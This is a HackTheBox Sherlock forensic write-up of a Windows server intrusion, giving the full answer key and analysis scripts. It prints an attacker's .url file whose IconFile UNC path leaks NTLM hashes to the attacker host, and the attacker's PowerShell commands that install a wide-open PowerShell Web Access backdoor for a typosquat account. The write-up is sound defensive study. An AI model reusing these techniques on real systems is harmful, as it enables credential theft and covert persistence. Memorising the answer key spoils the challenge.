---
tags:
  - CTF
  - HackTheBox
  - sherlock
  - writeup
  - dfir
  - windows-forensics
  - kape
  - evtx
  - registry-forensics
  - mft
  - sam-hive
  - password-spray
  - nethash-capture
  - net-ntlmv2
  - responder
  - pswa
  - powershell-web-access
  - winrm
  - rdp
  - rdp-reconnect
  - persistence
  - masquerading
  - typosquat
  - c2-exfil
  - mitre-t1110-003
  - mitre-t1187
  - mitre-t1021-001
  - mitre-t1136-001
  - mitre-t1505-003
difficulty: Medium
platform: HackTheBox
scenario: Windows Endpoint Intrusion Triage
date: 2026-05-16
status: Solved ✅
artifacts:
  - $MFT
  - $LogFile
  - $J (USN journal)
  - $Recycle.Bin (per-user $I metadata)
  - Windows/System32/config/SAM
  - Windows/System32/config/SECURITY
  - Windows/System32/config/SOFTWARE
  - Windows/System32/config/SYSTEM
  - Windows/System32/winevt/logs/Security.evtx
  - Windows/System32/winevt/logs/Microsoft-Windows-PowerShellWebAccess%4Operational.evtx
  - Windows/System32/winevt/logs/Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx
  - Windows/System32/winevt/logs/Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx
  - Users/k.texus/NTUSER.DAT
  - Users/k.texus/AppData/Local/Microsoft/Edge/User Data/Default/History
  - Users/k.texus/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadline/ConsoleHost_history.txt
  - Users/k.texus/AppData/Roaming/Microsoft/Windows/Recent/*.lnk
  - inetpub/logs/LogFiles/W3SVC1/u_ex250611.log
flags:
  q1_failed_logons_before_success: 5
  q2_user_identified: v.hunter
  q3_open_share: Proposal
  q4_hash_capture_file: Proposal.url
  q5_fake_proposal_url: http://argonaut.ark/proposal.html
  q6_unc_path: \\192.168.189.129\%USERNAME%.icon
  q7_hash_format: Net-NTLMv2
  q8_second_user_fullname: Kuneo Texus
  q9_rdp_login_utc: 2025-06-11 14:44:48
  q10_project_folder: C:\ProjectArk
  q11_archive_name: arkproj.zip
  q12_total_bytes: 783907
  q13_c2_domain: yourc2filemanager.cn
  q14_suspicious_user: t.minami
  q15_install_command: Install-WindowsFeature -Name WindowsPowerShellWebAccess -IncludeManagementTools
  q16_required_protocol: WinRM
  q17_backdoor_confirmed_utc: 2025-06-11 14:54:55
  q18_session_id: LIBERYSV08\t.minami.250611.075455
  q19_session_terminated_utc: 2025-06-11 14:55:40
  q20_attacker_share: ProjectArk
---

# Liberty — HackTheBox Sherlock

## Scenario

Liberty, a corporate IT operation, launched a $100M+ initiative aimed at "granting true freedom to humanity." A system administrator on the project's Windows server discovered a shared folder configured with Full Control permissions for Everyone and escalated the finding as a potential security incident. Threat Intelligence has separately reported that an employee's credentials were harvested by a RedLine Stealer infection on a different endpoint, and those creds are suspected to have provided initial access to this server. Triage artifacts pulled from the affected endpoint require analysis to determine what occurred, what was taken, and what persistence the threat actor established.

---

## Summary

A threat actor performed a network-based password spray against the Liberty server from `192.168.189.129`, validating credentials for `v.hunter` after five failed attempts targeting other usernames. The actor then leveraged a misconfigured "Everyone Full Control" SMB share named `Proposal` to plant a `.url` file with an `IconFile=\\192.168.189.129\%USERNAME%.icon` directive. When the project manager Kuneo Texus opened the folder, Explorer attempted to resolve the icon over SMB, leaking his Net-NTLMv2 hash to the attacker. The hash was cracked offline and used to RDP-reconnect into Texus's interactive session. From there the attacker enumerated `C:\ProjectArk\`, archived seven project documents totaling 783,907 bytes into `arkproj.zip`, and exfiltrated to `yourc2filemanager.cn/upload.php`. For persistence the attacker installed PowerShell Web Access (PSWA), created a typosquat local account `t.minami` (modeled on the real employee `t.miami` / Tiana Miami), added it to the Remote Management Users group, and validated backdoor access through a brief PSWA session before logging out. MITRE ATT&CK techniques observed: T1110.003 (Password Spraying), T1187 (Forced Authentication), T1021.001 (RDP), T1136.001 (Local Account Creation), T1505.003 (Server Software Component — Web Shell / PSWA), T1036.005 (Masquerading: Match Legitimate Name), T1041 (Exfiltration Over C2 Channel).

---

## Questions & Answers

| # | Question | Answer |
|---|---|---|
| 1 | How many failed logon attempts before successfully identifying the correct credential pair? | `5` |
| 2 | What is the user that was identified by the threat actor? | `v.hunter` |
| 3 | Name of the shared folder accessible by all users? | `Proposal` |
| 4 | Name of the file uploaded to that share used to capture a hash? | `Proposal.url` |
| 5 | Full URL used by the threat actor to mimic the fake proposal? | `http://argonaut.ark/proposal.html` |
| 6 | Full UNC path of the network share used to capture the victim's hash? | `\\192.168.189.129\%USERNAME%.icon` |
| 7 | Format of the hash captured via this method? | `Net-NTLMv2` |
| 8 | Full name of the second compromised user? | `Kuneo Texus` |
| 9 | When did the threat actor connect to the server via RDP (UTC)? | `2025-06-11 14:44:48` |
| 10 | Full path of the folder storing project files? | `C:\ProjectArk` |
| 11 | Name of the archive file created by the threat actor? | `arkproj.zip` |
| 12 | Total bytes of files compressed (excluding Zone.Identifier)? | `783907` |
| 13 | Domain of the C2 website the archive was uploaded to? | `yourc2filemanager.cn` |
| 14 | Name of the suspicious user found on the server? | `t.minami` |
| 15 | Full command used to install the web-based backdoor feature? | `Install-WindowsFeature -Name WindowsPowerShellWebAccess -IncludeManagementTools` |
| 16 | Which protocol has to be enabled to use this feature? | `WinRM` |
| 17 | UTC timestamp when the threat actor confirmed backdoor access? | `2025-06-11 14:54:55` |
| 18 | Session ID of this connection? | `LIBERYSV08\t.minami.250611.075455` |
| 19 | UTC timestamp when the session was terminated? | `2025-06-11 14:55:40` |
| 20 | Name of the share created by the threat actor during the invasion? | `ProjectArk` |

> [!note]
> **Answer format gotchas observed in this room.**
> - **Q7** rejected `NetNTLMv2` (no hyphen) and accepted `Net-NTLMv2` (hyphenated).
> - **Q8** and **Q14** both wanted the SAM V-structure FullName field, not the SAM username. Q14 also flipped the obvious naming-similarity heuristic — see Dead Ends.
> - **Q9** the canonical RDP timestamp is the Security event 4624 (Logon Type 10) `SystemTime`, not the RemoteConnectionManager 1149 auth-accepted time (which is ~2 seconds earlier).

---

## Artifacts

| Artifact | Format | Purpose |
|---|---|---|
| `$MFT` | NTFS Master File Table | File metadata, resident content extraction for small files |
| `$LogFile` | NTFS journal | Transaction-level filesystem activity |
| `$Extend/$J` | USN journal | File-creation and modification history |
| `$Recycle.Bin/S-1-5-21-.../$IXXXXXXX.zip` | Recycle Bin metadata | Deleted file path and timestamp |
| `Security.evtx` | Windows Event Log | Authentication events (4624, 4625, 4720, 4634) |
| `Microsoft-Windows-PowerShellWebAccess%4Operational.evtx` | Windows Event Log | PSWA session activation/termination |
| `Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx` | Windows Event Log | RDP authentication events (1149) |
| `Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx` | Windows Event Log | RDP session events (21, 22, 25) |
| `SAM` hive | Registry | Local user accounts, FullName, Comment, RID, last logon |
| `SYSTEM` hive | Registry | Computer name, share definitions (LanmanServer\Shares) |
| `inetpub/logs/LogFiles/W3SVC1/u_ex*.log` | IIS W3C log | PSWA HTTP requests with timestamps and source IPs |
| `NTUSER.DAT` (k.texus) | Registry | User-specific Explorer state |
| `ConsoleHost_history.txt` (k.texus) | Plain text | PowerShell command history |
| `History` (Edge, k.texus) | SQLite | Browser visits and downloads |
| `Users/k.texus/AppData/Roaming/Microsoft/Windows/Recent/*.lnk` | LNK files | File access traces |

Collection format: KAPE-style triage collection (NTFS metadata + selected user/system artifacts). No raw disk image, no memory dump, no PCAP.

---

## Toolchain Setup

```bash
sudo apt update
sudo apt install -y python3-pip libevtx-utils libregf-utils libesedb-utils jq xmlstarlet sqlite3 pipx

# Rust-based EVTX dumper (fast and reliable - far superior to python-evtx)
wget -qO /tmp/evtx_dump \
  https://github.com/omerbenamram/evtx/releases/latest/download/evtx_dump-v0.11.2-x86_64-unknown-linux-gnu
chmod +x /tmp/evtx_dump
sudo mv /tmp/evtx_dump /usr/local/bin/evtx_dump
evtx_dump --version

# Python tooling in a venv to avoid PEP 668 conflicts on modern Kali
python3 -m venv ~/venv-dfir
source ~/venv-dfir/bin/activate
pip install regipy mft LnkParse3 impacket
```

> [!important]
> **Use `evtx_dump -o jsonl`, not `-o xml`, for grep/jq workflows.** The XML output prefixes each event with a `Record N` header which makes the file invalid as a single XML document (xmlstarlet rejects it with "Start tag expected"). JSONL gives one well-formed JSON object per line that `jq` and Python `json.loads()` parse cleanly.

---

## Initial Triage

Inventory the collection structure:

```bash
cd ~/sherlocks/liberty
find Windows/System32/winevt/logs -name "*.evtx" -size +100k | sort   # Active logs
ls -la inetpub/logs/LogFiles/W3SVC1/                                  # IIS logs present
ls -la "Users/" | grep -v "^d.*\."                                    # Human users
find Users -name "ConsoleHost_history.txt"                            # PowerShell history
find Users -name "History" -path "*Edge*"                             # Browser history
ls -la \$Recycle.Bin/                                                 # Deleted files
```

Key findings from initial walk:

- Two human user profiles: `k.texus` and `t.minami` (both with NTUSER.DAT and AppData populated)
- IIS logs from June 8-11, 2025 — most recent file is `u_ex250611.log` at 7,027 bytes
- `Microsoft-Windows-PowerShellWebAccess%4Operational.evtx` is present (68KB — small but populated)
- PowerShell history exists for `k.texus` (343 bytes) — telling, since k.texus had no business with PowerShell remoting commands
- Recycle Bin contains a single `$I` metadata file in SID `S-1-5-21-3473629566-4134604280-926640063-1002`

The combination of PSWA logs, an unusual PowerShell history for a PM user, and a recently deleted item under a specific user SID telegraphed the structure of the case before any deep parsing began.

---

## Step 1 — Read the PowerShell history (the smoking gun)

The first move in any Windows DFIR triage is to read `ConsoleHost_history.txt` for every user profile. It's a flat text file maintained by PSReadline, capturing every command typed at an interactive PowerShell prompt. Attackers consistently forget about it.

```bash
cat "Users/k.texus/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadline/ConsoleHost_history.txt"
```

```
Install-WindowsFeature -Name WindowsPowerShellWebAccess -IncludeManagementTools
Install-PswaWebApplication -UseTestCertificate
Add-PswaAuthorizationRule -UserName * -ComputerName * -ConfigurationName *
Enable-PSRemoting -Force
Test-WSMan
Get-Service -Name WinRM
net localgroup "remote management users" t.minami /add
net user t.minami
Install-WindowsFeature -Name Web-Server -IncludeManagementTools
cd ..
cd .\Windows\System32\drivers\etc
ls
notepad hosts
```

This single file answers Q15, Q16 (via dependency), and implicates t.minami before any account-creation event log has been touched. Reading top to bottom:

1. **Q15:** `Install-WindowsFeature -Name WindowsPowerShellWebAccess -IncludeManagementTools` installs PSWA
2. `Install-PswaWebApplication -UseTestCertificate` — creates the IIS web application
3. `Add-PswaAuthorizationRule -UserName * -ComputerName * -ConfigurationName *` — wide-open ACL (any user, any computer, any session config)
4. **Q16:** `Enable-PSRemoting -Force` — turns on **WinRM** (PSWA tunnels through WinRM internally)
5. `net localgroup "remote management users" t.minami /add` — adds t.minami to the group required for PSWA access
6. `notepad hosts` — opens the hosts file (presumably to add `argonaut.ark` → attacker IP)

**Q15:** `Install-WindowsFeature -Name WindowsPowerShellWebAccess -IncludeManagementTools`
**Q16:** `WinRM`

> [!tip]
> **`ConsoleHost_history.txt` is the single highest-yield artifact in Windows interactive-shell intrusion analysis.** Every user gets one at `Users/<name>/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadline/`. Always read it before opening any log. It captures plaintext commands across reboots and survives Defender clearing AV-detectable artifacts.

---

## Step 2 — Identify the share configuration from the SYSTEM hive

SMB share definitions live in the registry at `HKLM\SYSTEM\CurrentControlSet\Services\LanmanServer\Shares`. Pull them offline with regipy:

```bash
source ~/venv-dfir/bin/activate
python3 << 'EOF'
from regipy.registry import RegistryHive
reg = RegistryHive('/home/kali/sherlocks/liberty/Windows/System32/config/SYSTEM')
shares = reg.get_key(r'\ControlSet001\Services\LanmanServer\Shares')
for v in shares.get_values():
    print(f"{v.name}: {v.value}")
EOF
```

```
Proposal:   Path=C:\Users\k.texus\Desktop\Project Proposal | Remark=This share is 
            used to store project proposal and allow anyone on this computer to 
            put a file to it and Texus will review them
Users:      Path=C:\Users (default builtin)
ProjectArk: Path=C:\ProjectArk
```

The `Proposal` share's Remark explicitly states it allows "anyone on this computer to put a file to it" — confirming the SOC's finding of Everyone Full Control. `ProjectArk` is a second non-builtin share; given Q20's wording, this is the share created by the attacker during the intrusion.

**Q3:** `Proposal`
**Q20:** `ProjectArk`

> [!warning]
> **Verify share permissions, not just share existence.** Two non-builtin shares appear in the registry. Only the share Remark and the SOC's prior reporting distinguish the legitimate misconfiguration (Proposal) from the attacker artifact (ProjectArk). Always cross-reference share definitions against business need and creation timestamps. Both shares appear identical at the registry-key level; the metadata around them tells the real story.

---

## Step 3 — Reconstruct the password spray from Security.evtx

Convert the Security log to JSONL for stream-parsing:

```bash
cd ~/sherlocks/liberty
/usr/local/bin/evtx_dump -o jsonl Windows/System32/winevt/logs/Security.evtx > evtx-xml/Security.jsonl
wc -l evtx-xml/Security.jsonl
# 3135 events
```

Pull all 4624 (success) and 4625 (failure) events from the attacker IP:

```bash
python3 << 'EOF'
import json
events = []
with open('evtx-xml/Security.jsonl') as f:
    for line in f:
        e = json.loads(line)
        eid = e['Event']['System']['EventID']
        if eid not in (4624, 4625): continue
        data = e['Event'].get('EventData', {})
        ip = None; tgt = None; ltype = None
        if isinstance(data.get('Data'), list):
            for d in data['Data']:
                if d.get('@Name') == 'IpAddress':       ip = d.get('#text')
                if d.get('@Name') == 'TargetUserName':  tgt = d.get('#text')
                if d.get('@Name') == 'LogonType':       ltype = d.get('#text')
        else:
            ip = data.get('IpAddress'); tgt = data.get('TargetUserName'); ltype = data.get('LogonType')
        if ip != '192.168.189.129': continue
        t = e['Event']['System']['TimeCreated']['#attributes']['SystemTime']
        events.append((t, eid, tgt, ltype))
events.sort()
for t, eid, tgt, ltype in events[:20]:
    print(f'{t} | eid={eid} | tgt={tgt:20} | type={ltype}')
EOF
```

```
2025-06-11T14:35:51.801282Z | eid=4624 | tgt=ANONYMOUS LOGON     | type=3
2025-06-11T14:35:56.300517Z | eid=4625 | tgt=t.miami             | type=3
2025-06-11T14:35:56.321112Z | eid=4625 | tgt=a.kimaga            | type=3
2025-06-11T14:35:56.339309Z | eid=4625 | tgt=y.wsasua            | type=3
2025-06-11T14:35:56.362553Z | eid=4625 | tgt=k.tasaga            | type=3
2025-06-11T14:35:56.383452Z | eid=4625 | tgt=n.nokoda            | type=3
2025-06-11T14:35:56.401892Z | eid=4624 | tgt=v.hunter            | type=3   ★ success
```

Five failed 4625 events in an 83-millisecond burst, immediately followed by a successful 4624 for `v.hunter`. Textbook password spray: one password tried against many usernames in rapid succession. The leading `ANONYMOUS LOGON` is the spray tool establishing a null SMB session to enumerate usernames before the spray begins.

**Q1:** `5`
**Q2:** `v.hunter`

> [!tip]
> **Password spray detection signature: many 4625 events from one source within seconds, with each event targeting a different username.** Compare to brute force, which targets a single username with many passwords. The temporal cluster (sub-second between attempts) and username diversity are the distinguishing signals. Sigma rules can detect this with a windowed `count distinct(TargetUserName)` of 4625 events grouped by source IP.

---

## Step 4 — Find the hash-capture file via $MFT resident extraction

KAPE collected the share path metadata but did not exfiltrate the share contents themselves. The files `Proposal.url` and `newproposal.txt` are missing from the Users/k.texus/Desktop/ tree on disk, even though MFT entries reference them. Because both files are tiny (<700 bytes), their content is stored **resident** in the MFT entry's `$DATA` attribute, not in external clusters. Carving the MFT directly recovers the file content:

```bash
python3 << 'EOF'
import re
with open('/home/kali/sherlocks/liberty/$MFT', 'rb') as f:
    mft = f.read()

RECORD_SIZE = 1024
for i in range(0, len(mft), RECORD_SIZE):
    record = mft[i:i+RECORD_SIZE]
    if len(record) < 100 or record[:4] != b'FILE': continue
    name_utf16 = record.decode('utf-16-le', errors='ignore')
    for target in ['Proposal.url', 'newproposal.txt']:
        if target in name_utf16:
            print(f"\n=== MFT record at {i} | contains '{target}' ===")
            ascii_repr = record.decode('latin-1', errors='replace')
            for m in re.finditer(r'[\x20-\x7e\r\n\t]{8,}', ascii_repr):
                s = m.group().strip()
                if len(s) > 8:
                    print(f"  {s}")
            break
EOF
```

```
=== MFT record at 9115648 | contains 'Proposal.url' ===
  [InternetShortcut]
  URL=http://argonaut.ark/proposal.html
  WorkingDirectory=C:\Users\
  IconFile=\\192.168.189.129\%USERNAME%.icon
  IconIndex=1

=== MFT record at 9122816 | contains 'newproposal.txt' ===
  Greeting project manager! your contractor here! I have
  ade a new proposal for our project and you can click another file on this 
  folder to go directly to my private website!
  If you have any question regarding of this proposal, please send it to 
  argonaut@project.ark
```

The Proposal.url contents are the full hash-capture mechanism in 5 lines. The `IconFile=\\192.168.189.129\%USERNAME%.icon` directive instructs Windows Explorer to fetch an icon from an SMB share on the attacker's host. The moment any user browses the folder containing the `.url` file, Explorer initiates an authenticated SMB connection to `192.168.189.129`, sending a Net-NTLMv2 challenge-response with the **viewing user's credentials**. The attacker's Responder/Inveigh listener captures the hash.

The `%USERNAME%` environment variable expansion is the elegant detail: the requested icon filename will be `<viewing-user>.icon`, so the captured filename itself reveals who clicked.

The `newproposal.txt` is the social engineering lure. It addresses "project manager" directly — `k.texus` per SAM Comment field — and instructs the user to "click another file on this folder," ensuring Explorer opens the directory view that triggers the icon fetch.

**Q4:** `Proposal.url`
**Q5:** `http://argonaut.ark/proposal.html`
**Q6:** `\\192.168.189.129\%USERNAME%.icon`
**Q7:** `Net-NTLMv2`

> [!tip]
> **MFT entries store small files resident.** For files under approximately 700 bytes, the `$DATA` attribute fits inside the 1024-byte MFT record itself. This means `.url`, `.lnk`, small `.txt`, configuration snippets, and many other forensically-relevant artifacts can be recovered from a $MFT alone even when the filesystem clusters they would otherwise occupy are missing from the collection. Always pull the $MFT when triage data is incomplete.

> [!warning]
> **`.url` files are weaponizable in many ways.** The `IconFile=` field accepts UNC paths and Windows Explorer resolves them on folder-open without user interaction. The same trick works with `.scf`, `.library-ms`, and certain `.lnk` files. Modern Windows still allows this by default; Microsoft has not removed the attack surface despite years of awareness.

---

## Step 5 — Trace the RDP login

The Security event 4624 with `LogonType=10` (RemoteInteractive) is the canonical evidence of an RDP logon. Pull all RDP logons:

```bash
python3 << 'EOF'
import json
with open('evtx-xml/Security.jsonl') as f:
    for line in f:
        e = json.loads(line)
        if e['Event']['System']['EventID'] != 4624: continue
        data = e['Event'].get('EventData', {})
        if isinstance(data.get('Data'), list):
            ltype = next((d.get('#text') for d in data['Data'] if d.get('@Name')=='LogonType'), None)
        else:
            ltype = data.get('LogonType')
        if ltype != '10': continue
        t = e['Event']['System']['TimeCreated']['#attributes']['SystemTime']
        if isinstance(data.get('Data'), list):
            tgt = next((d.get('#text') for d in data['Data'] if d.get('@Name')=='TargetUserName'), '?')
            ip  = next((d.get('#text') for d in data['Data'] if d.get('@Name')=='IpAddress'), '?')
        else:
            tgt = data.get('TargetUserName'); ip = data.get('IpAddress')
        print(f'{t} | {tgt} | {ip}')
EOF
```

```
2025-06-11T14:44:48.081909Z | k.texus | 192.168.189.129
2025-06-11T14:44:48.081932Z | k.texus | 192.168.189.129
```

Cross-correlate with the TerminalServices logs to confirm session activity:

```
RemoteConnectionManager 1149   14:44:46.558  k.texus from 192.168.189.129  (auth accepted)
Security 4624 Type 10           14:44:48.082  k.texus from 192.168.189.129  (logon)
LocalSessionManager 25          14:44:50.405  LIBERYSV08\k.texus from 192.168.189.129 (session reconnect)
```

EventID 25 in LocalSessionManager indicates **session reconnect**, not new logon — meaning k.texus had an existing disconnected RDP session that the attacker reconnected to using the cracked credentials. This is operationally significant: the attacker inherited whatever applications and shells Texus had previously left running, including any authenticated network mounts.

**Q9:** `2025-06-11 14:44:48`

> [!note]
> **RDP reconnection vs new session is forensically meaningful.** EventID 21 = new session logon, EventID 25 = session reconnect. Reconnects inherit the prior user's running processes, mapped drives, and open files. An attacker reconnecting to a disconnected session can immediately access resources the victim had open, bypassing fresh authentication for any resources cached in the session.

---

## Step 6 — Identify the project folder, archive, and exfil chain

The Recycle Bin metadata file gives away the deleted archive:

```bash
ls -la "\$Recycle.Bin/S-1-5-21-3473629566-4134604280-926640063-1002/"
# $ILDSQT3.zip — 80 bytes ($I metadata only, $R data file not in collection)
```

Decode the $I structure (Windows 10+ format):

```bash
python3 << 'EOF'
import struct, datetime
with open('$Recycle.Bin/S-1-5-21-3473629566-4134604280-926640063-1002/$ILDSQT3.zip', 'rb') as f:
    data = f.read()
version = struct.unpack('<Q', data[0:8])[0]
filesize = struct.unpack('<Q', data[8:16])[0]
deltime = struct.unpack('<Q', data[16:24])[0]
pathlen = struct.unpack('<I', data[24:28])[0]
path = data[28:28+(pathlen*2)].decode('utf-16-le').rstrip('\x00')
unix_ts = (deltime - 116444736000000000) / 10000000
print(f"Original path:  {path}")
print(f"Original size:  {filesize} bytes")
print(f"Deleted at:     {datetime.datetime.fromtimestamp(unix_ts, datetime.UTC).isoformat()}")
EOF
```

```
Original path:  C:\ProjectArk\arkproj.zip
Original size:  684315 bytes
Deleted at:     2025-06-11T14:55:48 UTC
```

**Q10:** `C:\ProjectArk`
**Q11:** `arkproj.zip`

For Q12, enumerate the source files via $MFT and sum their sizes, explicitly excluding any `:Zone.Identifier` ADS entries:

```bash
python3 << 'EOF'
from mft import PyMftParser
parser = PyMftParser("/home/kali/sherlocks/liberty/$MFT")
total = 0
for entry in parser.entries():
    if not entry.full_path: continue
    path = str(entry.full_path)
    if path.startswith('ProjectArk/') and path.count('/') == 1:
        name = path.split('/')[-1]
        size = entry.file_size or 0
        if 'Zone.Identifier' in name: continue
        if size > 0:
            print(f"  {name:50} {size:>10}")
            total += size
print(f"\nTotal: {total}")
EOF
```

```
Allocated Budget planning.xlsx                          13857
Full timeline GANTT.xlsx                               132675
Project Ark Present to board.pptx                       74110
Project Ark Scope and Planing.docx                      16395
Project Ark Scope and Planing.pdf                      255143
Strakeholders.xlsx                                       5380
diagram.png                                            286347
Total: 783907
```

**Q12:** `783907`

Edge browser history reveals the C2 destination:

```bash
sqlite3 "Users/k.texus/AppData/Local/Microsoft/Edge/User Data/Default/History" \
  "SELECT datetime((last_visit_time/1000000)-11644473600, 'unixepoch') AS t, url FROM urls;"
```

```
2025-06-11 14:46:28 | http://yourc2filemanager.cn/
2025-06-11 14:46:44 | http://yourc2filemanager.cn/upload.php
```

Note: the C2 visit at 14:46:44 occurred **after** the RDP reconnect (14:44:48) but **before** PSWA installation. The attacker did exfil first, then installed the backdoor — pragmatic ordering, since exfil might fail and they wanted to secure the data before adding noisy persistence indicators.

**Q13:** `yourc2filemanager.cn`

---

## Step 7 — Triage local accounts via the SAM hive

The single most decisive artifact for Q14 is the SAM V-structure FullName field. Every legitimate account on a managed system has a populated FullName and Comment set during onboarding. Attacker-created accounts almost universally don't.

```bash
python3 << 'EOF'
from regipy.registry import RegistryHive
import struct

reg = RegistryHive('/home/kali/sherlocks/liberty/Windows/System32/config/SAM')
users_key = reg.get_key(r'\SAM\Domains\Account\Users')
for sk in users_key.iter_subkeys():
    if sk.name == 'Names': continue
    for val in sk.get_values():
        if val.name != 'V' or not val.value: continue
        data = val.value
        base = 0xCC
        def field(idx):
            desc = idx * 12
            off = struct.unpack('<I', data[desc:desc+4])[0]
            ln  = struct.unpack('<I', data[desc+4:desc+8])[0]
            if ln == 0: return ''
            return data[base+off:base+off+ln].decode('utf-16-le', errors='replace')
        u = field(1); fn = field(2); cm = field(3)
        if u and not u.startswith('Built'):
            print(f"  RID {sk.name}: user='{u}' fullname='{fn}' comment='{cm}'")
EOF
```

```
RID 000003E9 (1001): user='t.miami'    fullname='Tiana Miami'      comment='Senior Software Engineer'
RID 000003EA (1002): user='k.texus'    fullname='Kuneo Texus'      comment='Lead Project Manager & Local Admin'
RID 000003EB (1003): user='n.nokoda'   fullname='Ninomae Nodoka'   comment='Vtuber fan & Senior Ass Kissing, jk agile scrume whatever master'
RID 000003EC (1004): user='v.hunter'   fullname='Virakuya Hunter'  comment='Consultant'
RID 000003ED (1005): user='t.minami'   fullname=''                 comment=''
```

Cross-reference with `pwd_set` timestamps from the F-structure:

```
RID 1001 (t.miami):  pwd_set=2025-06-07T13:50:06   last_logon=never
RID 1002 (k.texus):  pwd_set=2025-06-07T13:52:19   last_logon=2025-06-11T14:44:48  (RDP)
RID 1003 (n.nokoda): pwd_set=2025-06-07T13:52:03   last_logon=never
RID 1004 (v.hunter): pwd_set=2025-06-07T13:58:51   last_logon=2025-06-11T14:37:24  (spray + share access)
RID 1005 (t.minami): pwd_set=2025-06-11T14:48:17   last_logon=2025-06-11T14:55:40  (PSWA backdoor)
```

The pattern is unmistakable:

- **Four legitimate accounts** (RIDs 1001-1004) created during system provisioning on June 7, each with populated FullName and Comment
- **One attacker-created account** (RID 1005) created during the intrusion on June 11, with **blank FullName and blank Comment**, both matching the timeframe of the PSWA installation

The naming of `t.minami` is also significant. The real employee `t.miami` (Tiana Miami) is a Senior Software Engineer. The attacker created `t.minami` — adding a single character to mimic the real username. To a casual `net user` listing, both accounts look equally plausible. Without the FullName check, an analyst could mistake t.minami for the legitimate user.

**Q8:** `Kuneo Texus` (RDP-compromised account, the project manager Texus addressed in the lure)
**Q14:** `t.minami`

> [!warning]
> **The SAM V-structure FullName field is the single strongest legitimacy signal for Windows local accounts.** Legitimate accounts have populated FullName and Comment fields set during HR-driven onboarding. Attacker-created accounts almost always have these fields blank because the attacker doesn't know or care about the corporate naming convention. This is a far more reliable triage signal than naming-similarity heuristics, which can mislead in both directions (see Dead Ends).

---

## Step 8 — Confirm the PSWA backdoor session

PSWA writes its own dedicated operational log. Pull the relevant events:

```bash
/usr/local/bin/evtx_dump -o xml \
  Windows/System32/winevt/logs/Microsoft-Windows-PowerShellWebAccess%4Operational.evtx \
  > /tmp/pswa.xml
grep -E "<EventID>|SessionId|UserName|TimeCreated" /tmp/pswa.xml
```

```
TimeCreated 14:54:52   EventID 784   UserName: LIBERYSV08\t.minami   (auth request)
TimeCreated 14:54:55   EventID 769   ★ Activate Session ★
                                     SessionId: LIBERYSV08\t.minami.250611.075455
TimeCreated 14:55:40   EventID 770   Deactivate Session
                                     SessionId: LIBERYSV08\t.minami.250611.075455
```

Cross-correlated with IIS logs from `inetpub/logs/LogFiles/W3SVC1/u_ex250611.log`:

```
14:54:23 - 14:54:55  GET sequence to /pswa/, /default.aspx, /logon.aspx (initial page load)
14:54:55             POST /pswa/en-US/logon.aspx → 302 (successful auth, redirect)
14:54:55             GET  /pswa/ with cs-username=LIBERYSV08\t.minami → 302
14:54:55             GET  /pswa/en-US/console.aspx → 200 (console rendered)
14:55:08             POST /pswa/en-US/console.aspx/ExecuteCommand → 200 (attacker ran a command)
14:55:40             POST /pswa/en-US/console.aspx/TerminateSession → 200 (clean logout)
```

The PSWA session ID format encodes the username and a local-time timestamp: `LIBERYSV08\t.minami.<YYMMDD>.<HHMMSS>`. The server's local time was UTC-7 (PDT), so `075455` corresponds to `14:54:55 UTC`. The session lasted 45 seconds — long enough to verify backdoor access, run one command, and exit cleanly.

**Q17:** `2025-06-11 14:54:55`
**Q18:** `LIBERYSV08\t.minami.250611.075455`
**Q19:** `2025-06-11 14:55:40`

> [!note]
> **PSWA session lifecycle events: 784 (auth requested), 769 (session activated), 770 (session deactivated), 776 (session ended).** Session IDs encode the local server time, not UTC — adjust for the server's configured timezone when correlating with other UTC-normalized artifacts.

---

## Incident Timeline

```
14:35:51 UTC  Anonymous SMB probe from 192.168.189.129 (spray tool enumeration)
14:35:56 UTC  Password spray: 5 failed (t.miami, a.kimaga, y.wsasua, k.tasaga, n.nokoda)
14:35:56 UTC  Spray identifies v.hunter — Net-NTLM auth succeeds [Q1, Q2]
14:35-37     v.hunter session writes Proposal.url to \\LIBERYSV08\Proposal\
14:37:24 UTC  Final v.hunter activity (last_logon update on RID 1004)
14:??:?? UTC  Kuneo Texus (project manager) browses Proposal share
              → Explorer fetches \\192.168.189.129\k.texus.icon via SMB
              → Net-NTLMv2 hash leaked to attacker, captured on Responder
              → Hash cracked offline (k.texus credential recovered) [Q4, Q5, Q6, Q7]
14:42:57 UTC  Network logon (Type 3) as k.texus from 192.168.189.129 (cred test)
14:43:21 UTC  Stray 4625 for username 'user' from 192.168.189.129 (fat-finger)
14:43:24 UTC  k.texus 4798 (cred validated)
14:44:46 UTC  RDP auth accepted for k.texus (TS-RemoteConnectionManager 1149)
14:44:48 UTC  Security 4624 Type 10 for k.texus (canonical RDP logon) [Q9]
14:44:50 UTC  RDP session 25 (reconnect) — inherits prior k.texus session state
14:46:28 UTC  Edge browses to http://yourc2filemanager.cn/ [Q13]
14:46:44 UTC  POST to /upload.php (arkproj.zip exfil, 684315 bytes archived)
14:48:17 UTC  RID 1005 created: t.minami account (blank FullName, blank Comment) [Q14]
14:48-54     Install-WindowsFeature WindowsPowerShellWebAccess [Q15, Q16]
              Enable-PSRemoting -Force, Add-PswaAuthorizationRule (wildcards)
              net localgroup "remote management users" t.minami /add
14:54:23 UTC  Attacker browses to https://192.168.189.131/pswa/ from 192.168.189.129
14:54:55 UTC  PSWA event 769 — session activated as t.minami [Q17, Q18]
14:55:08 UTC  PSWA ExecuteCommand POST (single test command)
14:55:40 UTC  PSWA event 770 — session deactivated cleanly [Q19]
14:55:48 UTC  arkproj.zip moved to Recycle Bin
ProjectArk   New SMB share created at C:\ProjectArk [Q20]
              (timing relative to other events not explicitly logged)
```

---

## Indicators of Compromise

| Type | Value | Context |
|---|---|---|
| IP | `192.168.189.129` | Attacker source (password spray, RDP, Responder, PSWA, exfil) |
| Domain | `yourc2filemanager.cn` | C2 exfiltration destination |
| Domain | `argonaut.ark` | Fake proposal lure URL host (likely planted in hosts file) |
| Email | `argonaut@project.ark` | Lure contact in newproposal.txt |
| User | `t.minami` | Attacker-created persistence account (typosquat of t.miami) |
| File | `C:\Users\k.texus\Desktop\Project Proposal\Proposal.url` | Hash-capture file |
